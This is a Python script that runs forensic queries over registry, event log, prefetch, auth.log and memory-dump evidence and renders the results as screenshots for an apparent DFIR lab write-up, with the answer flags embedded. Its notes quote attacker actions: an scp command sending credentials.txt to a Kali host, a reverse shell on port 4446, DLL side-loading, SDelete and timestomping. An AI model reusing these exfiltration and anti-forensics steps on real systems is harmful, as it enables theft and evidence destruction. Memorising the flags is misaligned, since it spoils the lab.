"""Chạy lệnh thật cho từng câu, lấy output và render thành ảnh PNG (terminal style) bằng shot.py.
Usage: python gen_shots.py [prefix-filter]
"""
import subprocess, sys, json, os, re
sys.path.insert(0, os.path.dirname(__file__))
import shot
from playwright.sync_api import sync_playwright

IMG = r'D:\for\OT\writeup\images'
C67 = r'D:\for\OT\B6,7\case102\C'
W67 = r'D:\for\OT\work\b67'
L8 = r'D:\for\OT\b8\extract\uac-debian-linux-20261020061214'
W9 = r'D:\for\OT\work\b9'
SC = r'D:\for\OT\work\scripts'
PY = 'python'

def ps(script):
    pre = "[Console]::OutputEncoding=[Text.Encoding]::UTF8; $ProgressPreference='SilentlyContinue'; "
    r = subprocess.run(['powershell.exe', '-NoProfile', '-Command', pre + script.replace("%%", "%")], capture_output=True, text=True, encoding='utf-8', errors='replace')
    return (r.stdout + r.stderr).strip('\n')

def sh(script):
    r = subprocess.run(['bash', '-c', script], capture_output=True, text=True, encoding='utf-8', errors='replace')
    return (r.stdout + r.stderr).strip('\n')

def py(args):
    env = dict(os.environ, PYTHONIOENCODING='utf-8')
    r = subprocess.run([PY] + args, capture_output=True, text=True, encoding='utf-8', errors='replace', env=env)
    return (r.stdout + r.stderr).strip('\n')

EV = "$ev = Import-Csv '%s\\evtx.csv'; " % W67
P4688 = ("function D($e){ $d=@{}; (($e.Payload|ConvertFrom-Json).EventData.Data) | %% { $d[$_.'@Name']=$_.'#text' }; $d }; ")

SPECS = [
# ---------------- Buổi 6-7 ----------------
dict(out='b67_q01_solve1.png', title='Registry Explorer (regipy) - SYSTEM hive: Tcpip\\Parameters\\Interfaces',
     cmd=r'python reg.py "%s\Windows\System32\config\SYSTEM" "\ControlSet001\Services\Tcpip\Parameters\Interfaces" ip' % C67,
     run=lambda: py([SC + r'\reg.py', C67 + r'\Windows\System32\config\SYSTEM', r'\ControlSet001\Services\Tcpip\Parameters\Interfaces', 'ip']),
     hl=['DhcpIPAddress'], note='Flag: DhcpIPAddress = 192.168.220.131 (interface đang dùng, LastWrite 2026-10-05)'),
dict(out='b67_q02_solve1.png', title='Registry Explorer (regipy) - SAM hive: Users\\000003E9 (revil)',
     cmd=r'python reg.py "%s\Windows\System32\config\SAM" "\SAM\Domains\Account\Users\000003E9" internet' % C67,
     run=lambda: py([SC + r'\reg.py', C67 + r'\Windows\System32\config\SAM', r'\SAM\Domains\Account\Users\000003E9', 'internet']),
     hl=['InternetUserName'], note='Flag: InternetUserName (Microsoft account dùng để đăng nhập) = revilsyndromex09@proton.me'),
dict(out='b67_q03_solve1.png', title='DB Browser for SQLite - Edge History: bảng urls (ngày 2026-10-05)',
     cmd=r'python edge.py "%s\Users\revil\AppData\Local\Microsoft\Edge\User Data\Default\History" urls' % C67,
     run=lambda: py([SC + r'\edge.py', C67 + r'\Users\revil\AppData\Local\Microsoft\Edge\User Data\Default\History', 'urls']),
     hl=['web.libera.chat'], note='Flag: web chat IRC Libera.Chat -> http://web.libera.chat/ ; sau đó là các link Google Drive gửi qua chat'),
dict(out='b67_q04_solve1.png', title='DB Browser for SQLite - Edge History: bảng downloads',
     cmd=r'python edge.py "...\Edge\User Data\Default\History" downloads',
     run=lambda: py([SC + r'\edge.py', C67 + r'\Users\revil\AppData\Local\Microsoft\Edge\User Data\Default\History', 'downloads']),
     hl=[r'IT-security\.rar', 'id=6'], note='Flag Q4: IT-security.rar (tải từ drive.usercontent.google.com, link nhận trong web chat)'),
dict(out='b67_q05_solve1.png', title='DB Browser for SQLite - downloads.end_time của IT-security.rar',
     cmd=r'python edge.py "...\Edge\User Data\Default\History" downloads  |  Select-String -Context 0,6 "id=6"',
     run=lambda: '\n'.join(py([SC + r'\edge.py', C67 + r'\Users\revil\AppData\Local\Microsoft\Edge\User Data\Default\History', 'downloads']).split('\n')[-7:]),
     hl=['end_time', 'state=1'], note='Flag Q5: end_time = 2026-10-05 09:57:19 (UTC), state=1 COMPLETE, received = total = 68659669 bytes'),
dict(out='b67_q05_solve2.png', title='MFTECmd $J (UsnJrnl) - xác nhận file .crdownload được rename thành IT-security.rar',
     cmd=r'Select-String -Path %s\j.csv -Pattern "IT-security.rar|Unconfirmed 903933" | select -First 9' % W67,
     run=lambda: ps(r"Select-String -Path '%s\j.csv' -Pattern 'IT-security.rar,|Unconfirmed 903933' | select -First 9 | %% { ($_.Line -split ',')[0,2,6,8,9] -join '  |  ' }" % W67),
     hl=['RenameNewName'], note='Chrome/Edge tải vào "Unconfirmed *.crdownload" rồi rename khi xong; Edge ghi end_time 09:57:19 sau khi quét xong.'),
dict(out='b67_q06_solve1.png', title='EvtxECmd - Security 4688 (Process Creation) của mssecurity.exe',
     cmd=r"$ev = Import-Csv %s\evtx.csv; $ev | ? {$_.EventId -eq 4688 -and $_.ExecutableInfo -match 'mssecurity'} | select TimeCreated,ExecutableInfo,PayloadData1" % W67,
     run=lambda: ps(EV + "$ev | ? {$_.EventId -eq 4688 -and $_.ExecutableInfo -match 'mssecurity'} | select @{n='TimeCreated';e={$_.TimeCreated.Substring(0,19)}},ExecutableInfo,PayloadData1 | ft -AutoSize | Out-String -Width 220"),
     hl=[r'IT-security\\IT-security\\mssecurity\.exe\s+Parent process: C:\\Windows\\explorer'], note='Flag: C:\\Users\\revil\\Downloads\\IT-security\\IT-security\\mssecurity.exe (giải nén IT-security.rar bằng WinRAR rồi chạy từ explorer)'),
dict(out='b67_q06_solve2.png', title='PECmd - Prefetch MSSECURITY.EXE-7C210137.pf (FilesLoaded)',
     cmd=r"Import-Csv %s\pf.csv | ? ExecutableName -eq 'MSSECURITY.EXE' | %% { $_.FilesLoaded -split ', ' } | Select-String 'MSSECURITY'" % W67,
     run=lambda: ps("Import-Csv '%s\\pf.csv' | ? ExecutableName -eq 'MSSECURITY.EXE' | %% { $_.FilesLoaded -split ', ' } | Select-String 'MSSECURITY' | %% { $_.Line }" % W67),
     hl=['MSSECURITY.EXE'], note='Prefetch xác nhận đường dẫn thực thi: \\USERS\\REVIL\\DOWNLOADS\\IT-SECURITY\\IT-SECURITY\\MSSECURITY.EXE'),
dict(out='b67_q07_solve1.png', title='AmcacheParser - Amcache_UnassociatedFileEntries.csv',
     cmd=r"Import-Csv %s\amcache_unassociated.csv | ? Name -eq 'mssecurity.exe' | fl FileKeyLastWriteTimestamp,SHA1,FullPath,Size,LinkDate" % W67,
     run=lambda: ps("Import-Csv '%s\\amcache_unassociated.csv' | ? Name -eq 'mssecurity.exe' | fl FileKeyLastWriteTimestamp,SHA1,FullPath,Size,LinkDate,BinaryType | Out-String -Width 200" % W67),
     hl=['^SHA1'], note='Flag: SHA1 = 89d43b0ea91f0f48de102a4db345478213879db1'),
dict(out='b67_q08_solve1.png', title='EvtxECmd - 4688 raw payload: TokenElevationType / MandatoryLabel của mssecurity.exe',
     cmd=r"$ev | ? {$_.EventId -eq 4688 -and $_.Payload -match 'mssecurity.exe' -and $_.Payload -match 'explorer'} | % { D $_ } | ...",
     run=lambda: ps(EV + P4688 + "$ev | ? {($_.EventId -eq 4688 -and $_.Payload -match 'mssecurity' -and $_.Payload -match 'explorer') -or ($_.EventId -eq 4688 -and $_.ExecutableInfo -match 'consent.exe' -and $_.TimeCreated -lt '2026-10-05 10:16')} | %% { $d = D $_; '{0}  {1,-70} TokenElevationType={2}  MandatoryLabel={3}  TargetUser={4}' -f $_.TimeCreated.Substring(0,19), $d.NewProcessName, $d.TokenElevationType, $d.MandatoryLabel, $d.TargetUserName }"),
     hl=['mssecurity.exe'], note='%%1937 = TokenElevationTypeFull (token Admin đã elevate qua UAC/consent.exe), S-1-16-12288 = High Integrity -> Flag: Administrator'),
dict(out='b67_q09_solve1.png', title='PECmd - MSSECURITY.EXE: RunCount / LastRun / PreviousRun',
     cmd=r"Import-Csv %s\pf.csv | ? ExecutableName -eq 'MSSECURITY.EXE' | fl SourceFilename,RunCount,LastRun,PreviousRun0,PreviousRun1" % W67,
     run=lambda: ps("Import-Csv '%s\\pf.csv' | ? ExecutableName -eq 'MSSECURITY.EXE' | fl ExecutableName,RunCount,LastRun,PreviousRun0,PreviousRun1,Volume0Name | Out-String -Width 200" % W67),
     hl=['PreviousRun1'], note='RunCount=3 -> lần chạy đầu tiên là PreviousRun1 = 2026-10-05 10:11:50 (khớp Amcache 10:11:50 và 4688 lúc 10:11:49.96)'),
dict(out='b67_q10_solve1.png', title='SrumECmd - SRUM NetworkUsages của mssecurity.exe',
     cmd=r"Import-Csv %s\srum_networkusages.csv | ? ExeInfo -match 'mssecurity' | fl Timestamp,ExeInfo,UserName,BytesReceived,BytesSent" % W67,
     run=lambda: ps("Import-Csv '%s\\srum_networkusages.csv' | ? ExeInfo -match 'mssecurity' | fl Timestamp,ExeInfo,UserName,BytesReceived,BytesSent,InterfaceType | Out-String -Width 200" % W67),
     hl=['BytesSent'], note='Flag: BytesSent = 49943'),
dict(out='b67_q11_solve1.png', title='PECmd + 4688 - SDELETE64.EXE (Sysinternals SDelete) chạy từ Downloads\\xgame',
     cmd=r"Import-Csv pf.csv | ? ExecutableName -eq 'SDELETE64.EXE' | fl ...;  $ev | ? {$_.EventId -eq 4688 -and $_.ExecutableInfo -match 'sdelete'}",
     run=lambda: ps(("Import-Csv '%s\\pf.csv' | ? ExecutableName -eq 'SDELETE64.EXE' | fl ExecutableName,RunCount,LastRun,PreviousRun0,PreviousRun1,PreviousRun2,PreviousRun3 | Out-String -Width 200; " % W67) + EV + "$ev | ? {$_.EventId -eq 4688 -and $_.ExecutableInfo -match 'sdelete'} | %% { $_.TimeCreated.Substring(0,19) + '  ' + $_.ExecutableInfo + '  <- ' + $_.PayloadData1 }"),
     hl=['sdelete64.exe', 'SDELETE64.EXE'], note='Flag: sdelete64 - file bị ghi đè rồi đổi tên AAAA...->ZZZZ... trước khi xóa (dấu hiệu SDelete trong $J)'),
dict(out='b67_q11_solve2.png', title='MFTECmd $J - dấu vết SDelete: IT-security.rar bị đổi tên AAAAAAAAAAA.AAA ... ZZZZZZZZZZZ.ZZZ rồi xóa',
     cmd=r"Select-String -Path %s\j.csv -Pattern '^(IT-security.rar|[A-Z]{11}\.[A-Z]{3}),.*10:53:.*,(DataOverwrite|RenameNewName|FileDelete.Close),' -CaseSensitive" % W67,
     run=lambda: ps(r"Select-String -Path '%s\j.csv' -Pattern '^(IT-security.rar|[A-Z]{11}\.[A-Z]{3}),.*10:53:.*,(DataOverwrite|RenameNewName|FileDelete.Close),' -CaseSensitive | %% { ($_.Line -split ',')[0,2,8,9] -join '  |  ' }" % W67),
     hl=['DataOverwrite', 'FileDelete'], note='SDelete: DataOverwrite -> rename 26 lần (A..Z) -> FileDelete lúc 10:53:31'),
dict(out='b67_q12_solve1.png', title='MFTECmd $MFT - entry 302040 mssecurity.exe: $STANDARD_INFORMATION (0x10) vs $FILE_NAME (0x30)',
     cmd=r"Select-String -Path %s\mft.csv -Pattern '^302040,' | %% { $h=(gc mft.csv -TotalCount 1) -split ','; ... }" % W67,
     run=lambda: ps(r"$h = (Get-Content '%s\mft.csv' -TotalCount 1).TrimStart([char]0xFEFF) -split ','; $l = (Select-String -Path '%s\mft.csv' -Pattern '^302040,').Line -split ','; 'EntryNumber','InUse','ParentPath','FileName','SI<FN','uSecZeros','Created0x10','Created0x30','LastModified0x10','LastModified0x30','LastRecordChange0x10','LastRecordChange0x30' | %% { '{0,-22}: {1}' -f $_, $l[[array]::IndexOf($h,$_)] }" % (W67, W67)),
     hl=['Created0x10', 'SI<FN', 'uSecZeros'], note='Timestomp: $SI Created = 2026-08-29 12:31:46.0000000 (uSec = 0) < $FN Created 2026-10-05 -> Flag: 2026-08-29'),
dict(out='b67_q12_solve2.png', title='$J + 4688 - Tstomp.exe sửa BasicInfo (timestamp) của mssecurity.exe lúc 11:02:11',
     cmd=r"Select-String j.csv 'mssecurity.exe,.*BasicInfoChange';  $ev | ? {$_.EventId -eq 4688 -and $_.ExecutableInfo -match 'Tstomp'}",
     run=lambda: ps((r"Select-String -Path '%s\j.csv' -Pattern '^mssecurity.exe,.*BasicInfoChange' | %% { ($_.Line -split ',')[0,8,9] -join '  |  ' }; '---'; " % W67) + EV + "$ev | ? {$_.EventId -eq 4688 -and $_.ExecutableInfo -match 'Tstomp'} | %% { $_.TimeCreated.Substring(0,19) + '  ' + $_.ExecutableInfo }"),
     hl=['11:02:11'], note='5 lần chạy Tstomp 10:36-10:39 không có tác dụng (mssecurity.exe đang chạy -> file bị khóa); lần 11:02:11 mới đổi được thời gian'),
dict(out='b67_q13_solve1.png', title='MFTECmd $J - FileCreate các file .rar trong Downloads (sắp xếp theo thời gian)',
     cmd=r"Select-String -Path %s\j.csv -Pattern '^(IT-security|it_tools_set|xgame)\.rar,.*,FileCreate,'" % W67,
     run=lambda: ps(r"Select-String -Path '%s\j.csv' -Pattern '^(IT-security|it_tools_set|xgame)\.rar,.*(,FileCreate,|RenameNewName,)' | %% { ($_.Line -split ',')[0,6,8,9] -join '  |  ' }" % W67),
     hl=['it_tools_set.rar', 'xgame.rar'], note='Sau IT-security.rar: it_tools_set.rar (10:26:50) rồi xgame.rar (10:50:08) -> Flag: it_tools_set.rar, xgame.rar'),
dict(out='b67_q13_solve2.png', title='PECmd - WinRAR.exe FilesLoaded: nội dung giải nén của 2 archive',
     cmd=r"Import-Csv %s\pf.csv | ? ExecutableName -eq 'WINRAR.EXE' | %% { $_.FilesLoaded -split ', ' } | Select-String 'DOWNLOADS\\(XGAME|TIMER|IT_TOOLS)'" % W67,
     run=lambda: ps(r"Import-Csv '%s\pf.csv' | ? ExecutableName -eq 'WINRAR.EXE' | %% { $_.FilesLoaded -split ', ' } | Select-String 'DOWNLOADS\\(XGAME|TIMER|IT_TOOLS)' | %% { $_.Line }" % W67),
     hl=['TSTOMP', 'TVIEW', 'CCCLEAN', 'SDELETE64.EXE'], note='it_tools_set.rar -> Timer\\Tstomp.exe, Timer\\Tview.exe ; xgame.rar -> xgame\\ccclean.ps1, sdelete*.exe'),
dict(out='b67_q14_solve1.png', title='EvtxECmd - Microsoft-Windows-PowerShell/Operational & Windows PowerShell (400/403)',
     cmd=r"$ev | ? {$_.Channel -match 'PowerShell' -and $_.EventId -in 4100,4104,400,403 -and ($_.Payload -match 'ccclean')}",
     run=lambda: ps(EV + "$ev | ? {$_.Channel -match 'PowerShell' -and $_.EventId -in 4100,4104,400,403 -and $_.Payload -match 'ccclean'} | % { $t = ($_.PayloadData1 + ' ' + $_.PayloadData2 + ' ' + $_.PayloadData3 + ' ' + $_.ExecutableInfo) -replace '[ ]+',' '; $k = $t.IndexOf('ccclean'); $t = $t.Substring([Math]::Max(0,$k-90)); if ($t.Length -gt 130) { $t = $t.Substring(0,130) }; '{0}  {1,-42} {2,-5} ...{3}' -f $_.TimeCreated.Substring(0,19), $_.Channel, $_.EventId, $t }"),
     hl=['ccclean.ps1'], note='powershell -ExecutionPolicy Bypass -File .\\xgame\\ccclean.ps1 chạy lúc 10:55:07 (PID 4320), dừng 11:02:11 đúng lúc Tstomp chạy -> Flag: ccclean.ps1'),
dict(out='b67_q15_solve1.png', title='EvtxECmd - 4688: chuỗi tiến trình ccclean.ps1 -> Tstomp.exe (NewProcessId / ProcessId)',
     cmd=r"$ev | ? {$_.EventId -eq 4688 -and $_.Payload -match 'Tview|Tstomp|ccclean|0x10E0'} | % { D $_ } | select NewProcessName,NewProcessId,ProcessId",
     run=lambda: ps(EV + P4688 + "$ev | ? {$_.EventId -eq 4688 -and ($_.Payload -match 'Timer\\\\\\\\T' -or $_.TimeCreated -like '2026-10-05 10:55:07*' -and $_.Payload -match 'powershell')} | %% { $d = D $_; '{0}  {1,-48} NewPID={2,-6}({3,5})  ParentPID={4,-6}({5,5})' -f $_.TimeCreated.Substring(0,19), $d.NewProcessName, $d.NewProcessId, [Convert]::ToInt32($d.NewProcessId,16), $d.ProcessId, [Convert]::ToInt32($d.ProcessId,16) }; ''; $s='Tstomp.exe:1472:4320'; 'MD5(\"' + $s + '\") = ' + ([BitConverter]::ToString([Security.Cryptography.MD5]::Create().ComputeHash([Text.Encoding]::ASCII.GetBytes($s))) -replace '-','').ToLower()"),
     hl=['11:02:11', 'MD5'], note='Tệp chạy cuối: Tstomp.exe, PID 0x5C0=1472, Parent PID 0x10E0=4320 (powershell chạy ccclean.ps1)'),
# ---------------- Buổi 8 ----------------
dict(out='b8_q01_solve1.png', title='UAC live_response - hostnamectl / debian_version',
     cmd=r'cat live_response/network/hostnamectl.txt; cat "[root]/etc/debian_version"',
     run=lambda: sh("cd '%s'; grep -E 'Static hostname|Operating System|Kernel|Virtualization' live_response/network/hostnamectl.txt; echo '--- [root]/etc/debian_version:'; cat '[root]/etc/debian_version'" % L8.replace('\\', '/')),
     hl=['Operating System', '^13'], note='Flag: Debian (Debian GNU/Linux 13 "trixie", bản 13.7)'),
dict(out='b8_q02_solve1.png', title='auth.log - SSH brute force từ 192.168.220.129',
     cmd=r'grep -c "Failed password" auth.log; grep "Failed password" auth.log | head -6',
     run=lambda: sh("cd '%s/[root]/var/log'; echo -n 'Số lần Failed password: '; grep -c 'Failed password' auth.log; grep 'Failed password' auth.log | head -6 | cut -c1-140; echo ...; grep -E 'PAM 5 more authentication failures' auth.log | head -2 | cut -c1-170" % L8.replace('\\', '/')),
     hl=['Failed password', 'more authentication failures'], note='131 lần đăng nhập SSH sai liên tục (nhiều session song song) trong ~7 phút -> Flag: Brute_Force (T1110)'),
dict(out='b8_q03_solve1.png', title='auth.log - đăng nhập SSH thành công',
     cmd=r'grep -n "Accepted" auth.log',
     run=lambda: sh("cd '%s/[root]/var/log'; grep -n -E 'Accepted|New session 1[23] ' auth.log" % L8.replace('\\', '/')),
     hl=['Accepted password for kozy from 192.168.220.129 port 33050'], note='Lần đầu: 2026-10-20 05:38:03 (giờ máy, UTC-4) = 2026-10-20 09:38:03 UTC; user kozy'),
dict(out='b8_q06_solve1.png', title='/etc/passwd - UID của kozy',
     cmd=r'grep -E "^(kozy|sys_ch|fftp):" "[root]/etc/passwd"',
     run=lambda: sh("cd '%s'; grep -E '^(kozy|sys_ch|fftp):' '[root]/etc/passwd'" % L8.replace('\\', '/')),
     hl=['^kozy'], note='Flag: kozy:x:1000:1000 -> UID 1000 (auth.log cũng ghi "session opened for user kozy(uid=1000)")'),
dict(out='b8_q07_solve1.png', title='auth.log (sudo/useradd) + crontab của kozy - 2 kỹ thuật persistence',
     cmd=r'grep -E "useradd|new user|passwd fftp" auth.log; tail -1 /var/spool/cron/crontabs/kozy',
     run=lambda: sh("cd '%s/[root]'; grep -E 'COMMAND=/usr/sbin/useradd|new user|COMMAND=/usr/bin/passwd|password changed' var/log/auth.log | cut -c1-170; echo '--- var/spool/cron/crontabs/kozy:'; grep -E 'installed on|^[0-9*]' var/spool/cron/crontabs/kozy" % L8.replace('\\', '/')),
     hl=['new user', r'walk\.log'], note='T1136.001 Create Account: Local Account (useradd fftp)  |  T1053.003 Scheduled Task/Job: Cron (chạy walk.log mỗi giờ)'),
dict(out='b8_q08_solve1.png', title='auth.log - user mới được tạo',
     cmd=r'grep -E "useradd" auth.log',
     run=lambda: sh("cd '%s/[root]/var/log'; grep -E 'useradd' auth.log | cut -c1-175" % L8.replace('\\', '/')),
     hl=['name=fftp'], note='Flag: fftp (UID 1002, tạo bằng sudo useradd -m -s /bin/bash fftp lúc 06:08:49)'),
dict(out='b8_q09_solve1.png', title='Crontab kozy + bodyfile: tệp dùng cho persistence cron',
     cmd=r'tail -2 "[root]/var/spool/cron/crontabs/kozy"; grep -E "walk.log|crontabs/kozy" bodyfile/bodyfile.txt',
     run=lambda: sh("cd '%s'; tail -2 '[root]/var/spool/cron/crontabs/kozy'; echo '--- bodyfile:'; grep -E 'walk.log|crontabs/kozy' bodyfile/bodyfile.txt; echo '--- auth.log:'; grep 'chmod a+x' '[root]/var/log/auth.log' | cut -c1-160" % L8.replace('\\', '/')),
     hl=[r'/home/kozy/\.clean/walk\.log'], note='Flag: /home/kozy/.clean/walk.log (6.4 MB, rwx, được cron gọi "0 * * * *")'),
dict(out='b8_q10_solve1.png', title='~/.bash_history của kozy - lệnh kẻ tấn công gõ sau khi SSH vào',
     cmd=r'cat -n "[root]/home/kozy/.bash_history"',
     run=lambda: sh("cd '%s'; cat -n '[root]/home/kozy/.bash_history'" % L8.replace('\\', '/')),
     hl=['linpeas', '192.168.220.129', 'scp'], note='Q10: linpeas.sh (quét leo thang đặc quyền)  |  Q11: 192.168.220.129  |  Q12: lệnh scp gửi credentials.txt'),
dict(out='b8_q11_solve1.png', title='auth.log - IP nguồn của brute force & login',
     cmd=r'grep -oE "from [0-9.]+ port" auth.log | sort | uniq -c',
     run=lambda: sh("cd '%s/[root]/var/log'; grep -oE '(Failed|Accepted) password for [a-z]+ from [0-9.]+' auth.log | sort | uniq -c" % L8.replace('\\', '/')),
     hl=['192.168.220.129'], note='Flag: 192.168.220.129 (cũng là máy chủ host walk.log :9090 và đích scp)'),
dict(out='b8_q12_solve1.png', title='~/.bash_history - lệnh exfiltration',
     cmd=r'grep -n "scp" "[root]/home/kozy/.bash_history"; grep credentials.txt bodyfile/bodyfile.txt',
     run=lambda: sh("cd '%s'; grep -n 'scp' '[root]/home/kozy/.bash_history'; echo '--- bodyfile:'; grep 'credentials.txt' bodyfile/bodyfile.txt" % L8.replace('\\', '/')),
     hl=['scp credentials.txt'], note='Flag: scp credentials.txt kali@192.168.220.129:/home/kali/Desktop/'),
# ---------------- Buổi 9 ----------------
dict(out='b9_q01_solve1.png', title='Volatility 3 - windows.info',
     cmd=r'vol -f D:\for\OT\B9\myimage\myimage.raw windows.info',
     run=lambda: open(W9 + r'\info.txt', encoding='utf-8').read(),
     hl=['SystemTime'], note='Flag: SystemTime = 2026-10-30 11:29:59 (thời điểm dump; winpmem_mini_x64 PID 9220 cũng tạo lúc 11:29:59)'),
dict(out='b9_q02_solve1.png', title='Volatility 3 - windows.envars --pid 648 (biến COMPUTERNAME)',
     cmd=r'vol -f myimage.raw windows.envars --pid 648 | findstr /i "COMPUTERNAME USERDOMAIN"',
     run=lambda: sh("grep -i -E 'PID|COMPUTERNAME|USERDOMAIN' '%s/envars648.txt'" % W9.replace('\\', '/')),
     hl=['COMPUTERNAME'], note='Flag: DESKTOP-S2PQN78'),
dict(out='b9_q03_solve1.png', title='Volatility 3 - windows.netscan (kết nối của OneDrive.exe PID 5152)',
     cmd=r'vol -f myimage.raw windows.netscan | findstr "5152"',
     run=lambda: sh("grep -E 'Offset|5152' '%s/windows.netscan.txt' | sed 's/  */ /g' | cut -d'|' -f3-" % W9.replace('\\', '/')),
     hl=['4446'], note='Flag: 192.168.145.128:4446 (reverse shell, cổng không chuẩn; các kết nối 443 khác là OneDrive hợp lệ)'),
dict(out='b9_q04_solve1.png', title='Volatility 3 - windows.pstree (OneDrive.exe -> cmd.exe)',
     cmd=r'vol -f myimage.raw windows.pstree | findstr "PID 456 5152 6736 2264"',
     run=lambda: sh("grep -E 'PID|\\| *(456|5152|6736|2264) \\|' '%s/windows.pstree.txt' | grep -E 'PID|svchost.exe -k netsvcs|OneDrive.exe|cmd.exe|conhost' | grep -v -E '4044|6000|4532' | sed 's/  */ /g' | cut -d'|' -f1-4,10,13" % W9.replace('\\', '/')),
     hl=['5152', '6736'], note='Q4 PID 5152 | Q5 OneDrive.exe | Q6 CreateTime 2026-10-30 11:24:49 | Q7 tiến trình con cmd.exe PID 6736 (11:27:30, cùng lúc kết nối :4446 ESTABLISHED)'),
dict(out='b9_q04_solve2.png', title='Volatility 3 - windows.cmdline (PID 5152)',
     cmd=r'vol -f myimage.raw windows.cmdline --pid 5152',
     run=lambda: sh("grep -E 'PID|^\\* \\| *5152|\\| *5152 \\|' '%s/windows.cmdline.txt' | sed 's/  */ /g'" % W9.replace('\\', '/')),
     hl=['5152'], note='OneDrive.exe thật, chạy từ thư mục user với /background bởi Task Scheduler (svchost -k netsvcs)'),
dict(out='b9_q08_solve1.png', title='Volatility 3 - windows.dlllist --pid 5152 (DLL nạp từ thư mục ứng dụng)',
     cmd=r'vol -f myimage.raw windows.dlllist --pid 5152 | findstr /i "version.dll"',
     run=lambda: sh("grep -i -E 'PID|version.dll' '%s/dll5152.txt' | cut -f1-6,8" % W9.replace('\\', '/')),
     hl=[r'OneDrive\\VERSION\.dll'], note='version.dll bị nạp từ ...\\OneDrive\\ (cạnh OneDrive.exe) TRƯỚC bản thật System32\\version.dll -> DLL Side-Loading T1574.002'),
dict(out='b9_q08_solve2.png', title='strings trên VERSION.dll dump từ RAM',
     cmd=r'strings -n 6 file.0x8c822dd09d50.*.ImageSectionObject.version.dll.img | findstr /i "SIDELOAD 192.168 cmd.exe System32\version"',
     run=lambda: sh("strings -n 6 %s/dump/*.img | grep -i -E 'SIDELOAD|192\\.168|cmd\\.exe|System32.version|GetFileVersionInfoA$'" % W9.replace('\\', '/')),
     hl=['SIDELOAD'], note='Proxy DLL: forward các hàm GetFileVersionInfo* về System32\\version.dll, đồng thời mở cmd.exe kết nối 192.168.145.128'),
dict(out='b9_q09_solve1.png', title='Volatility 3 - windows.filescan (file object của DLL độc hại)',
     cmd=r'vol -f myimage.raw windows.filescan | findstr /i "OneDrive\version.dll OneDrive\OneDrive.exe"',
     run=lambda: sh("grep -i -E 'Local.Microsoft.OneDrive.(version.dll|OneDrive.exe)$' '%s/filescan.txt'" % W9.replace('\\', '/')),
     hl=['version.dll'], note='Flag: C:\\Users\\revil\\AppData\\Local\\Microsoft\\OneDrive\\VERSION.dll'),
dict(out='b9_q10_solve1.png', title='Volatility 3 - windows.dumpfiles --virtaddr 0x8c822dd09d50 + sha256sum',
     cmd='vol -f myimage.raw -o dump windows.dumpfiles --virtaddr 0x8c822dd09d50\nsha256sum dump/*',
     run=lambda: open(W9 + r'\dumpver.txt', encoding='utf-8').read() + '\n' + sh("cd '%s/dump'; ls -lgG --time-style=+; sha256sum *" % W9.replace('\\', '/')),
     hl=['ImageSectionObject.version.dll.img$'], note='SHA256 (ImageSectionObject) = d575546f42def34ca1a26c11da35f85b38da2364dc4678b40d09c6ce2c740944 - lưu ý trang header PE không còn trong RAM'),
]

if __name__ == '__main__':
    flt = sys.argv[1] if len(sys.argv) > 1 else ''
    with sync_playwright() as p:
        b = p.chromium.launch()
        pg = b.new_page(viewport={'width': 1600, 'height': 900})
        for s in SPECS:
            if not s['out'].startswith(flt):
                continue
            text = s['run']()
            spec = dict(out=os.path.join(IMG, s['out']), title=s['title'], cmd=s['cmd'], text=text, hl=s['hl'], note=s.get('note'))
            shot.render(spec, pg)
            print('ok', s['out'], len(text.splitlines()), 'lines')
        b.close()
